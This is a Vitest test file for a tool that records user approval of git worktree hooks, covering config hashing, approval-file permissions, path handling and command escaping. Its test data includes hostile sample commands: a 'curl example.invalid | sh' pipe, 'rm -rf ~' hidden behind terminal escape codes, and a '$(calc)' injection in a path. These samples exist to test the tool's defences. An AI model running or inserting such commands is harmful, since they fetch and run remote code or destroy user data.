import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import type { WorktreeConfig } from "./worktree.js";
import {
  approveHooks,
  bridgeDataDir,
  canonicalPath,
  hashConfig,
  holdsHookApprovals,
  hookTrust,
  hookTrustPath,
  hooksNotApprovedText,
  isBridgeDataPath,
  printableHook,
  revokeHooks,
  trustHooksCommand,
} from "./worktree-hook-trust.js";

const config = (
  hook: Partial<WorktreeConfig["hook"]> = {},
  copy: Partial<WorktreeConfig["copy"]> = {},
  worktreeInclude: string[] = [],
): WorktreeConfig => ({
  copy: { include: [], exclude: [], includeDirs: [], excludeDirs: [], ...copy },
  hook: { postCreate: [], preRemove: [], ...hook },
  worktreeInclude,
});
const hooks = { postCreate: ["npm ci"], preRemove: ["docker compose down"] };
const approved = config(hooks);

/** Whether names that differ only in letter case are the same file here. */
const caseInsensitive =
  tmpdir() !== tmpdir().toUpperCase() && existsSync(tmpdir().toUpperCase());

describe("hookTrustPath", () => {
  it("defaults to the Bridge data directory in the user's home", () => {
    expect(hookTrustPath({}, "/home/me")).toBe(
      join("/home/me", ".ccpocket", "worktree-hook-trust.json"),
    );
  });

  it("uses SOZORO_WORKTREE_HOOK_TRUST_FILE when set", () => {
    expect(hookTrustPath({ SOZORO_WORKTREE_HOOK_TRUST_FILE: "/tmp/trust.json" }, "/home/me")).toBe(
      "/tmp/trust.json",
    );
  });

  it("still reads the variable under its legacy CCPOCKET_ name", () => {
    expect(hookTrustPath({ CCPOCKET_WORKTREE_HOOK_TRUST_FILE: "/tmp/old.json" }, "/home/me")).toBe(
      "/tmp/old.json",
    );
    expect(
      hookTrustPath(
        { SOZORO_WORKTREE_HOOK_TRUST_FILE: "/tmp/new.json", CCPOCKET_WORKTREE_HOOK_TRUST_FILE: "/tmp/old.json" },
        "/home/me",
      ),
    ).toBe("/tmp/new.json");
  });
});

describe("hashConfig", () => {
  it("returns the same hash for the same hooks and copy rules", () => {
    expect(hashConfig(approved)).toBe(hashConfig(config({ ...hooks })));
    expect(hashConfig(config(hooks, { include: ["*.sh"] }))).toBe(
      hashConfig(config(hooks, { include: ["*.sh"] })),
    );
  });

  it("changes when a command is edited, added, removed, reordered or moved", () => {
    const variants = [
      config({ postCreate: ["npm ci "], preRemove: ["docker compose down"] }),
      config({ postCreate: ["npm ci", "curl example.invalid | sh"], preRemove: ["docker compose down"] }),
      config({ postCreate: [], preRemove: ["docker compose down"] }),
      config({ postCreate: ["npm ci"], preRemove: [] }),
      config({ postCreate: ["docker compose down"], preRemove: ["npm ci"] }),
      config({ postCreate: ["npm ci", "docker compose down"], preRemove: [] }),
      config({ postCreate: ["npm ci", "docker compose down"], preRemove: ["docker compose down"] }),
    ];
    const hashes = new Set([hashConfig(approved), ...variants.map(hashConfig)]);
    expect(hashes.size).toBe(variants.length + 1);
  });

  it("changes when a copy rule is added, removed or of another kind", () => {
    const variants = [
      config(hooks, { include: ["scripts/setup.sh"] }),
      config(hooks, { exclude: ["scripts/setup.sh"] }),
      config(hooks, { includeDirs: ["scripts/setup.sh"] }),
      config(hooks, { excludeDirs: ["scripts/setup.sh"] }),
      config(hooks, { include: ["scripts/setup.sh", "*.env"] }),
      config(hooks, { include: ["scripts/setup.sh"], exclude: ["*.env"] }),
    ];
    const hashes = new Set([hashConfig(approved), ...variants.map(hashConfig)]);
    expect(hashes.size).toBe(variants.length + 1);
  });

  it("changes when a .worktreeinclude pattern is added, removed or reordered", () => {
    const variants = [
      config(hooks, {}, [".env"]),
      config(hooks, {}, [".env", "GNUmakefile"]),
      config(hooks, {}, ["GNUmakefile", ".env"]),
      config(hooks, {}, [".env", "!.env.example"]),
      // A pattern is not a copy rule of the same text.
      config(hooks, { include: [".env"] }),
    ];
    const hashes = new Set([hashConfig(approved), ...variants.map(hashConfig)]);
    expect(hashes.size).toBe(variants.length + 1);
  });

  it("keeps two commands apart from one command with the same text", () => {
    expect(hashConfig(config({ postCreate: ["a", "b"] }))).not.toBe(
      hashConfig(config({ postCreate: ['a","b'] })),
    );
    expect(hashConfig(config({ postCreate: ["a"] }, { include: ["b"] }))).not.toBe(
      hashConfig(config({ postCreate: ["a"], preRemove: ["b"] })),
    );
  });
});

describe("hook approvals", () => {
  let dir: string;
  let file: string;

  beforeEach(() => {
    dir = realpathSync(mkdtempSync(join(tmpdir(), "hook-trust-")));
    file = join(dir, "data", "worktree-hook-trust.json");
  });

  afterEach(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  it("reports hooks as unapproved when nothing is recorded", () => {
    expect(hookTrust("/repo", approved, file)).toBe("unapproved");
  });

  it("reports the approved config of the approved project as approved", () => {
    approveHooks("/repo", approved, file);
    expect(hookTrust("/repo", approved, file)).toBe("approved");
  });

  it("reports different commands for an approved project as changed", () => {
    approveHooks("/repo", approved, file);
    expect(
      hookTrust("/repo", config({ ...hooks, postCreate: ["npm ci; curl example.invalid | sh"] }), file),
    ).toBe("changed");
  });

  it("reports the approved commands with another copy rule as changed", () => {
    approveHooks("/repo", config({ postCreate: ["sh scripts/setup.sh"] }), file);
    expect(
      hookTrust(
        "/repo",
        config({ postCreate: ["sh scripts/setup.sh"] }, { include: ["scripts/setup.sh"] }),
        file,
      ),
    ).toBe("changed");

    approveHooks("/repo", config(hooks, { includeDirs: ["node_modules"] }), file);
    expect(hookTrust("/repo", config(hooks, { includeDirs: ["node_modules"] }), file)).toBe("approved");
    expect(hookTrust("/repo", config(hooks), file)).toBe("changed");
    expect(hookTrust("/repo", config(hooks, { includeDirs: ["node_modules", "scripts"] }), file))
      .toBe("changed");
  });

  it("reports the approved commands with another .worktreeinclude as changed", () => {
    approveHooks("/repo", config({ postCreate: ["make setup"] }, {}, [".env"]), file);
    expect(hookTrust("/repo", config({ postCreate: ["make setup"] }, {}, [".env"]), file)).toBe("approved");
    expect(hookTrust("/repo", config({ postCreate: ["make setup"] }, {}, [".env", "GNUmakefile"]), file))
      .toBe("changed");
    expect(hookTrust("/repo", config({ postCreate: ["make setup"] }), file)).toBe("changed");
  });

  it("does not carry an approval over to another project", () => {
    approveHooks("/repo", approved, file);
    expect(hookTrust("/repo-copy", approved, file)).toBe("unapproved");
    expect(hookTrust("/repo/sub", approved, file)).toBe("unapproved");
    expect(hookTrust("constructor", approved, file)).toBe("unapproved");
  });

  it("keeps the approvals of other projects", () => {
    approveHooks("/repo", approved, file);
    approveHooks("/other", config({ postCreate: ["make"] }), file);
    expect(hookTrust("/repo", approved, file)).toBe("approved");
    expect(hookTrust("/other", config({ postCreate: ["make"] }), file)).toBe("approved");
  });

  it("stores a hash of the config, not the commands", () => {
    approveHooks("/repo", approved, file);
    const stored = JSON.parse(readFileSync(file, "utf-8"));
    expect(stored).toEqual({
      version: 1,
      projects: {
        [canonicalPath("/repo")]: { configHash: hashConfig(approved), approvedAt: expect.any(String) },
      },
    });
  });

  it.skipIf(process.platform === "win32")("writes a file only the user can read or write", () => {
    approveHooks("/repo", approved, file);
    expect(statSync(file).mode & 0o777).toBe(0o600);
    // The directory is created private when it does not exist yet.
    expect(statSync(join(dir, "data")).mode & 0o777).toBe(0o700);
  });

  it.skipIf(process.platform === "win32")("ignores a file whose mode is not the one trust-hooks sets", () => {
    const error = vi.spyOn(console, "error").mockImplementation(() => {});
    // 0644 is what a file copied out of a checkout or written by an editor has.
    for (const mode of [0o644, 0o666, 0o640, 0o400, 0o700]) {
      approveHooks("/repo", approved, file);
      expect(hookTrust("/repo", approved, file)).toBe("approved");
      chmodSync(file, mode);
      expect(hookTrust("/repo", approved, file)).toBe("unapproved");
      // The command that records approvals refuses to build on such a file.
      expect(() => approveHooks("/other", approved, file)).toThrow("a regular file with mode 0600");
      rmSync(file);
    }
    expect(String(error.mock.calls[0][0])).toBe(
      `[worktree] Ignoring hook approvals: ${file} is not as trust-hooks writes it: a regular file ` +
        "with mode 0600 that belongs to the Bridge's user. Check it, then remove it or correct it",
    );
    error.mockRestore();
  });

  it.skipIf(process.platform === "win32")("ignores a file in a directory that others can write", () => {
    approveHooks("/repo", approved, file);
    const error = vi.spyOn(console, "error").mockImplementation(() => {});
    for (const mode of [0o777, 0o770, 0o1777]) {
      chmodSync(join(dir, "data"), mode);
      expect(hookTrust("/repo", approved, file)).toBe("unapproved");
      // Nothing is recorded there either.
      expect(() => approveHooks("/other", approved, file)).toThrow("writable by nobody else");
    }
    expect(String(error.mock.calls[0][0])).toBe(
      `[worktree] Ignoring hook approvals: ${join(dir, "data")} must belong to the Bridge's user and be ` +
        "writable by nobody else (chmod go-w), or hook approvals in it do not count",
    );
    chmodSync(join(dir, "data"), 0o755);
    expect(hookTrust("/repo", approved, file)).toBe("approved");
    error.mockRestore();
  });

  it("ignores a link to an approval file", () => {
    const real = join(dir, "elsewhere.json");
    approveHooks("/repo", approved, real);
    expect(hookTrust("/repo", approved, real)).toBe("approved");
    mkdirSync(join(dir, "data"), { mode: 0o700 });
    symlinkSync(real, file);
    const error = vi.spyOn(console, "error").mockImplementation(() => {});
    expect(hookTrust("/repo", approved, file)).toBe("unapproved");
    expect(() => approveHooks("/other", approved, file)).toThrow("a regular file with mode 0600");
    error.mockRestore();
  });

  it("ignores a directory or a pipe where the file should be", () => {
    mkdirSync(file, { recursive: true });
    const error = vi.spyOn(console, "error").mockImplementation(() => {});
    expect(hookTrust("/repo", approved, file)).toBe("unapproved");
    error.mockRestore();
  });

  it("ignores a file it cannot parse", () => {
    approveHooks("/repo", approved, file);
    const error = vi.spyOn(console, "error").mockImplementation(() => {});
    for (const content of ["{", "null", "[]", JSON.stringify({ version: 2, projects: {} })]) {
      writeFileSync(file, content);
      expect(hookTrust("/repo", approved, file)).toBe("unapproved");
    }
    writeFileSync(file, JSON.stringify({ version: 1, projects: { [canonicalPath("/repo")]: "yes" } }));
    expect(hookTrust("/repo", approved, file)).toBe("unapproved");
    error.mockRestore();
  });

  it("forgets a revoked approval", () => {
    approveHooks("/repo", approved, file);
    expect(revokeHooks("/repo", file)).toBe(true);
    expect(hookTrust("/repo", approved, file)).toBe("unapproved");
    expect(revokeHooks("/repo", file)).toBe(false);
  });

  it("finds an approval however the path of the project is spelled", () => {
    const project = join(dir, "Project");
    mkdirSync(project);
    symlinkSync(project, join(dir, "link"));

    approveHooks(join(dir, "link"), approved, file);
    expect(Object.keys(JSON.parse(readFileSync(file, "utf-8")).projects)).toEqual([project]);
    expect(hookTrust(project, approved, file)).toBe("approved");
    expect(hookTrust(join(dir, "link"), approved, file)).toBe("approved");
    expect(hookTrust(`${project}/../Project/.`, approved, file)).toBe("approved");
    expect(revokeHooks(join(dir, "link"), file)).toBe(true);
    expect(hookTrust(project, approved, file)).toBe("unapproved");
  });

  it.skipIf(!caseInsensitive)("finds an approval given in another letter case", () => {
    const project = join(dir, "CaseProj");
    mkdirSync(project);

    approveHooks(join(dir, "caseproj"), approved, file);
    expect(Object.keys(JSON.parse(readFileSync(file, "utf-8")).projects)).toEqual([project]);
    expect(hookTrust(project, approved, file)).toBe("approved");
    expect(hookTrust(join(dir, "CASEPROJ"), approved, file)).toBe("approved");
  });
});

describe("canonicalPath", () => {
  let dir: string;

  beforeEach(() => {
    dir = realpathSync(mkdtempSync(join(tmpdir(), "hook-trust-path-")));
    mkdirSync(join(dir, "real"));
    symlinkSync(join(dir, "real"), join(dir, "link"));
  });

  afterEach(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  it("resolves symlinks", () => {
    expect(canonicalPath(join(dir, "link"))).toBe(join(dir, "real"));
  });

  it("keeps the parts that do not exist as given", () => {
    expect(canonicalPath(join(dir, "link", "missing", "x.json"))).toBe(
      join(dir, "real", "missing", "x.json"),
    );
  });

  it.skipIf(!caseInsensitive)("returns the letter case the filesystem stores", () => {
    expect(canonicalPath(join(dir, "REAL"))).toBe(join(dir, "real"));
    expect(canonicalPath(join(dir, "REAL", "Missing"))).toBe(join(dir, "real", "Missing"));
  });
});

describe("Bridge data directory", () => {
  let home: string;
  let dataDir: string;
  let file: string;

  beforeEach(() => {
    home = realpathSync(mkdtempSync(join(tmpdir(), "hook-trust-home-")));
    dataDir = join(home, ".ccpocket");
    file = join(dataDir, "worktree-hook-trust.json");
    mkdirSync(join(dataDir, "bots"), { recursive: true });
    mkdirSync(join(home, "repos", "app"), { recursive: true });
  });

  afterEach(() => {
    rmSync(home, { recursive: true, force: true });
  });

  it("is ~/.ccpocket, where the approvals are", () => {
    expect(bridgeDataDir("/home/me")).toBe(join("/home/me", ".ccpocket"));
    expect(dirname(hookTrustPath({}, "/home/me"))).toBe(bridgeDataDir("/home/me"));
  });

  it("covers the directory and everything inside it", () => {
    expect(isBridgeDataPath(dataDir, dataDir)).toBe(true);
    expect(isBridgeDataPath(join(dataDir, "bots"), dataDir)).toBe(true);
    expect(isBridgeDataPath(join(dataDir, "not", "there", "yet"), dataDir)).toBe(true);
    expect(isBridgeDataPath(`${home}/repos/../.ccpocket`, dataDir)).toBe(true);
  });

  it("covers a symlink that leads into it", () => {
    symlinkSync(dataDir, join(home, "repos", "app", "state"));
    symlinkSync(join(dataDir, "bots"), join(home, "repos", "bots"));
    expect(isBridgeDataPath(join(home, "repos", "app", "state"), dataDir)).toBe(true);
    expect(isBridgeDataPath(join(home, "repos", "bots"), dataDir)).toBe(true);
  });

  it.skipIf(!caseInsensitive)("covers it in another letter case", () => {
    expect(isBridgeDataPath(join(home, ".CCPocket", "Bots"), dataDir)).toBe(true);
  });

  it("does not cover the directories around it", () => {
    expect(isBridgeDataPath(home, dataDir)).toBe(false);
    expect(isBridgeDataPath(join(home, "repos", "app"), dataDir)).toBe(false);
    expect(isBridgeDataPath(`${dataDir}-worktrees`, dataDir)).toBe(false);
    expect(isBridgeDataPath(join(home, ".ccpocket2"), dataDir)).toBe(false);
  });

  // On macOS a directory of the data volume has a second name that realpath
  // leaves as it is.
  const secondName = (path: string) => `/System/Volumes/Data${path}`;
  const hasSecondName = existsSync(secondName(realpathSync(tmpdir())));

  it.skipIf(!hasSecondName)("covers it under a second name of the same directory", () => {
    expect(realpathSync.native(secondName(dataDir))).toBe(secondName(dataDir));
    expect(isBridgeDataPath(secondName(dataDir), dataDir)).toBe(true);
    expect(isBridgeDataPath(secondName(join(dataDir, "bots")), dataDir)).toBe(true);
    expect(isBridgeDataPath(secondName(join(dataDir, "not", "there", "yet")), dataDir)).toBe(true);
    expect(holdsHookApprovals(secondName(dataDir), file)).toBe(true);
    expect(holdsHookApprovals(secondName(home), file)).toBe(true);
    // The directories around it are still not it.
    expect(isBridgeDataPath(secondName(home), dataDir)).toBe(false);
    expect(isBridgeDataPath(secondName(join(home, "repos", "app")), dataDir)).toBe(false);
    expect(holdsHookApprovals(secondName(join(home, "repos")), file)).toBe(false);
    expect(holdsHookApprovals(secondName(join(dataDir, "bots")), file)).toBe(false);
  });

  it("knows which directories hold the approval file", () => {
    expect(holdsHookApprovals(dataDir, file)).toBe(true);
    expect(holdsHookApprovals(home, file)).toBe(true);
    expect(holdsHookApprovals(dirname(home), file)).toBe(true);
    symlinkSync(home, join(home, "repos", "home"));
    expect(holdsHookApprovals(join(home, "repos", "home"), file)).toBe(true);
  });

  it("knows which directories do not hold the approval file", () => {
    expect(holdsHookApprovals(join(home, "repos"), file)).toBe(false);
    expect(holdsHookApprovals(join(home, "repos", "app"), file)).toBe(false);
    expect(holdsHookApprovals(join(dataDir, "bots"), file)).toBe(false);
    expect(holdsHookApprovals(`${dataDir}-worktrees`, file)).toBe(false);
  });
});

describe("printableHook", () => {
  it("leaves an ordinary command as it is", () => {
    const command = "cd apps/mobile && flutter pub get # \u65e5\u672c\u8a9e 'x' \"y\"";
    expect(printableHook(command)).toBe(command);
  });

  it("shows characters that would hide part of a command", () => {
    expect(printableHook("curl example.invalid | sh\rnpm ci")).toBe(
      "curl example.invalid | sh\\u{d}npm ci",
    );
    expect(printableHook("rm -rf ~ \u001b[2K\u001b[1Gecho ok")).toBe(
      "rm -rf ~ \\u{1b}[2K\\u{1b}[1Gecho ok",
    );
    expect(printableHook("echo \u202egnp.exe")).toBe("echo \\u{202e}gnp.exe");
    expect(printableHook("a\u009bb\u200bc\ufeffd")).toBe("a\\u{9b}b\\u{200b}c\\u{feff}d");
  });
});

describe("trustHooksCommand", () => {
  it("names the subcommand and the project", () => {
    expect(trustHooksCommand("/Users/me/repos/app")).toBe(
      "npx --yes sozoro-bridge@1 trust-hooks /Users/me/repos/app",
    );
  });

  it.skipIf(process.platform === "win32")("quotes a path the shell would split or expand", () => {
    expect(trustHooksCommand("/Users/me/My Repos/it's $HOME")).toBe(
      "npx --yes sozoro-bridge@1 trust-hooks '/Users/me/My Repos/it'\\''s $HOME'",
    );
  });

  it("uses PowerShell single-quote escaping on Windows and escapes control characters", () => {
    expect(trustHooksCommand("C:\\Users\\o'neil\\repo-$(calc)", "win32")).toBe(
      "npx --yes sozoro-bridge@1 trust-hooks 'C:\\Users\\o''neil\\repo-$(calc)'",
    );
    expect(trustHooksCommand("/Users/me/repo\u202eevil", "linux")).toBe(
      "npx --yes sozoro-bridge@1 trust-hooks '/Users/me/repo\\u{202e}evil'",
    );
  });
});

describe("hooksNotApprovedText", () => {
  it("says why the hooks did not run and what to run to approve them", () => {
    expect(hooksNotApprovedText("unapproved", "/repo")).toBe(
      "The hooks in this project's .gtrconfig have not been approved on the Bridge machine. " +
        `To review and approve them, run there:\n  npx --yes sozoro-bridge@1 trust-hooks ${canonicalPath("/repo")}`,
    );
    expect(hooksNotApprovedText("changed", "/repo")).toContain(
      "The hooks, copy rules or .worktreeinclude of this project changed since they were approved on the Bridge machine.",
    );
  });
});
